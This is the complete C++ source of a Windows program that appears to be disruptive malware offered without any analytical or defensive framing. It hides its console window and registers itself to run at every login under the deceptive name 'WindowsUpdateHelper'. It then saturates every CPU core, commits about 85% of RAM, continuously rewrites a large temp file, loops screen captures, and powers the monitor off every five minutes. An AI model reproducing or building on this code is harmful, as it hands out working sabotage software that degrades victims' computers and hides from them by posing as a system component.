#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <string>
#include <thread>
#include <vector>
#include <atomic>
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "gdi32.lib")

static std::atomic<bool> g_run(true);
static std::vector<char*> g_mem;

static void cpu_burn() {
    volatile unsigned long long x = 1;
    while (g_run) {
        for (int i = 0; i < 1000000; i++) x = x * 1664525ULL + 1013904223ULL;
        if (x == 0) x = 1;
    }
}

static void ram_burn(size_t targetBytes) {
    while (g_run) {
        size_t left = targetBytes;
        while (left > 0 && g_run) {
            size_t chunk = min(left, (size_t)64 * 1024 * 1024);
            char* p = (char*)VirtualAlloc(nullptr, chunk, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (p) { memset(p, 0xAB, chunk); g_mem.push_back(p); left -= chunk; }
            else Sleep(100);
        }
        Sleep(5000);
        for (char* p : g_mem) VirtualFree(p, 0, MEM_RELEASE);
        g_mem.clear();
    }
}

static void disk_burn() {
    const DWORD sz = 64 * 1024 * 1024;
    char* buf = (char*)VirtualAlloc(nullptr, sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return;
    memset(buf, 0xCD, sz);
    char tmp[MAX_PATH]; GetTempPathA(MAX_PATH, tmp);
    std::string path = std::string(tmp) + "_load.bin";
    while (g_run) {
        HANDLE h = CreateFileA(path.c_str(), GENERIC_WRITE, 0, nullptr,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            DWORD written = 0;
            for (int i = 0; i < 8 && g_run; i++) WriteFile(h, buf, sz, &written, nullptr);
            CloseHandle(h);
        }
        Sleep(500);
    }
    VirtualFree(buf, 0, MEM_RELEASE);
}

static void gpu_burn() {
    while (g_run) {
        HDC dc = GetDC(nullptr);
        HDC mem = CreateCompatibleDC(dc);
        HBITMAP bmp = CreateCompatibleBitmap(dc, 1920, 1080);
        SelectObject(mem, bmp);
        for (int i = 0; i < 50 && g_run; i++)
            BitBlt(mem, 0, 0, 1920, 1080, dc, 0, 0, SRCCOPY);
        DeleteObject(bmp); DeleteDC(mem); ReleaseDC(nullptr, dc);
    }
}

static void monitor_off_loop() {
    for (;;) {
        Sleep(300000); // 5 minutes
        SendMessageTimeout(HWND_BROADCAST, WM_SYSCOMMAND, SC_MONITORPOWER, 2,
                           SMTO_ABORTIFHUNG, 1000, nullptr);
    }
}

static void persist() {
    wchar_t exe[MAX_PATH]; GetModuleFileNameW(nullptr, exe, MAX_PATH);
    HKEY k;
    RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                  0, KEY_SET_VALUE, &k);
    RegSetValueExW(k, L"WindowsUpdateHelper", 0, REG_SZ, (BYTE*)exe,
                   (DWORD)((wcslen(exe) + 1) * sizeof(wchar_t)));
    RegCloseKey(k);
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    persist();

    SYSTEM_INFO si{}; GetSystemInfo(&si);
    int cores = (int)si.dwNumberOfProcessors; if (cores < 1) cores = 1;
    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms); GlobalMemoryStatusEx(&ms);
    size_t ramTarget = (size_t)(ms.ullTotalPhys * 0.85);

    for (int i = 0; i < cores; i++) std::thread(cpu_burn).detach();
    std::thread([ramTarget]{ ram_burn(ramTarget); }).detach();
    std::thread(disk_burn).detach();
    std::thread(gpu_burn).detach();
    std::thread(monitor_off_loop).detach();

    for (;;) Sleep(60000);
}